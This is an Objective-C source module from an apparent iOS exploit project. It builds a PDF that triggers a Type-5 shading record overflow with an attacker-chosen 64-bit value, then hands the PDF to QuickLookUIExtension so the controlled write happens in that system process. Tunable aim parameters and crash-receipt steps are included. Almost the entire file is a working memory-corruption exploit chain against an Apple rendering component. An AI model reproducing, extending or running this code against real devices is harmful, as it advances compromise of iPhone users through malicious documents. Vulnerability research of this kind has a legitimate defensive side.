// ---------------------------------------------------------------------------
// AimViaQL.m - carry the 112611 AIMED WRITE into the EXTENSION's frame.
//
// Two things are already proven on this device (24A5380h):
//
//  1. Shading5Force.m writes a CHOSEN 64-bit value: the Type-5 record overflow
//     stores "%.17g" of the double whose IEEE-754 bits are that value, and the
//     module reports "AIMED WRITE CONFIRMED (our address, our page, our value)".
//     The overflow length is 8*R - 40, so R (the /Function's /Range) is the aim
//     dial and the literal is the payload.
//  2. QuickLookTrigger.m makes the SYSTEM render a PDF: QuickLookUIExtension
//     crashes with bug_type 309, reproducibly, from one remote command.
//
// Rendering #1 ourselves proves nothing, because the extension's frame is a
// different frame.  This module does both at once: build the aimed PDF, then
// hand it to QuickLookUIExtension so the overflow walks the EXTENSION's frame
// with OUR value.
//
// Tuning without a rebuild (set with `dvt launch --env`):
//   AIM   - hex 64-bit value to write        (default 0x0000414142434445)
//   NOUT  - /C0 copies, the aim dial          (default 2816)
//   VPR   - vertices per row                  (default 64)
//   ROWS  - vertex rows                       (default 2)
// A recognizable AIM makes the receipt self-identifying: if the extension's
// crash address or a register carries our pattern, the write is value-controlled
// in the extension's frame, which is the whole point of the module.
// ---------------------------------------------------------------------------
#import <Foundation/Foundation.h>
#import <UIKit/UIKit.h>
#import <CoreGraphics/CoreGraphics.h>
#import <QuickLook/QuickLook.h>
#import <stdlib.h>
#import <stdio.h>
#import "Modules.h"
#import "AppDelegate.h"
#import "Util.h"

static uint64_t envHex(const char *key, uint64_t dflt) {
    const char *v = getenv(key);
    if (!v || !*v) return dflt;
    return (uint64_t)strtoull(v, NULL, 0);   // accepts 0x... and decimal
}

static int envInt(const char *key, int dflt) {
    const char *v = getenv(key);
    if (!v || !*v) return dflt;
    return atoi(v);
}

// Self-contained preview plumbing (QuickLookTrigger.m's classes are file-local).
@interface AimItem : NSObject <QLPreviewItem>
@property (nonatomic, strong) NSURL *url;
- (instancetype)initWithURL:(NSURL *)u;
@end

@implementation AimItem
- (instancetype)initWithURL:(NSURL *)u {
    if ((self = [super init])) _url = u;
    return self;
}
- (NSURL *)previewItemURL { return _url; }
@end

@interface AimSrc : NSObject <QLPreviewControllerDataSource>
@property (nonatomic, strong) AimItem *item;
- (instancetype)initWithItem:(AimItem *)i;
@end

@implementation AimSrc
- (instancetype)initWithItem:(AimItem *)i {
    if ((self = [super init])) _item = i;
    return self;
}
- (NSInteger)numberOfPreviewItemsInPreviewController:(QLPreviewController *)c { return 1; }
- (id<QLPreviewItem>)previewController:(QLPreviewController *)c previewItemAtIndex:(NSInteger)i {
    return self.item;
}
@end

NSString *ModAimViaQuickLook(void) {
    NSMutableString *out = [NSMutableString string];
    uint64_t aim  = envHex("AIM",  0x0000414142434445ULL);
    int      nout = envInt("NOUT", 2816);
    int      vpr  = envInt("VPR",  64);
    int      rows = envInt("ROWS", 2);

    [out appendString:@"aimed Type-5 write, rendered by QuickLookUIExtension\n"];
    [out appendString:[NSString stringWithFormat:
        @"  AIM  = 0x%016llx\n  NOUT = %d (aim dial)\n  VPR  = %d\n  ROWS = %d\n",
        (unsigned long long)aim, nout, vpr, rows]];

    NSString *docs = [NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,
                                                          NSUserDomainMask, YES) firstObject];
    NSString *dst  = [docs stringByAppendingPathComponent:@"aim_ql.pdf"];
    NSFileManager *fm = [NSFileManager defaultManager];
    [fm removeItemAtPath:dst error:nil];

    // The literal is "%.17g" of the double whose bits are AIM, so the store puts
    // exactly those 8 bytes into the record array.
    int rc = write_pdf4(dst.fileSystemRepresentation, aim, nout, vpr, rows);
    if (rc != 0) {
        [out appendString:[NSString stringWithFormat:@"write_pdf4 rc=%d\n", rc]];
        return out;
    }
    unsigned long long sz = [fm attributesOfItemAtPath:dst error:nil].fileSize;
    [out appendString:[NSString stringWithFormat:
        @"staged %@ (%llu bytes)\n", dst, sz]];

    NSURL *url = [NSURL fileURLWithPath:dst];
    dispatch_async(dispatch_get_main_queue(), ^{
        @try {
            UIViewController *host = [UIApplication sharedApplication].keyWindow.rootViewController;
            if (!host) { AvePost(@"AIMQL: no host view controller"); return; }
            if (host.presentedViewController) { AvePost(@"AIMQL: already presenting"); return; }
            QLPreviewController *ql = [[QLPreviewController alloc] init];
            AimItem *item = [[AimItem alloc] initWithURL:url];
            ql.dataSource = [[AimSrc alloc] initWithItem:item];
            ql.modalPresentationStyle = UIModalPresentationFullScreen;
            [host presentViewController:ql animated:YES completion:^{
                AvePost([NSString stringWithFormat:
                    @"AIMQL: presented AIM=0x%016llx NOUT=%d - QuickLookUIExtension is overflowing with it",
                    (unsigned long long)aim, nout]);
            }];
        } @catch (NSException *e) {
            AvePost([NSString stringWithFormat:@"AIMQL threw: %@ / %@", e.name, e.reason]);
        }
    });
    [out appendString:@"QLPreviewController presented - the extension renders the aimed PDF now\n"];
    [out appendString:@"read the receipt with: pymobiledevice3 crash ls / crash pull\n"];
    return out;
}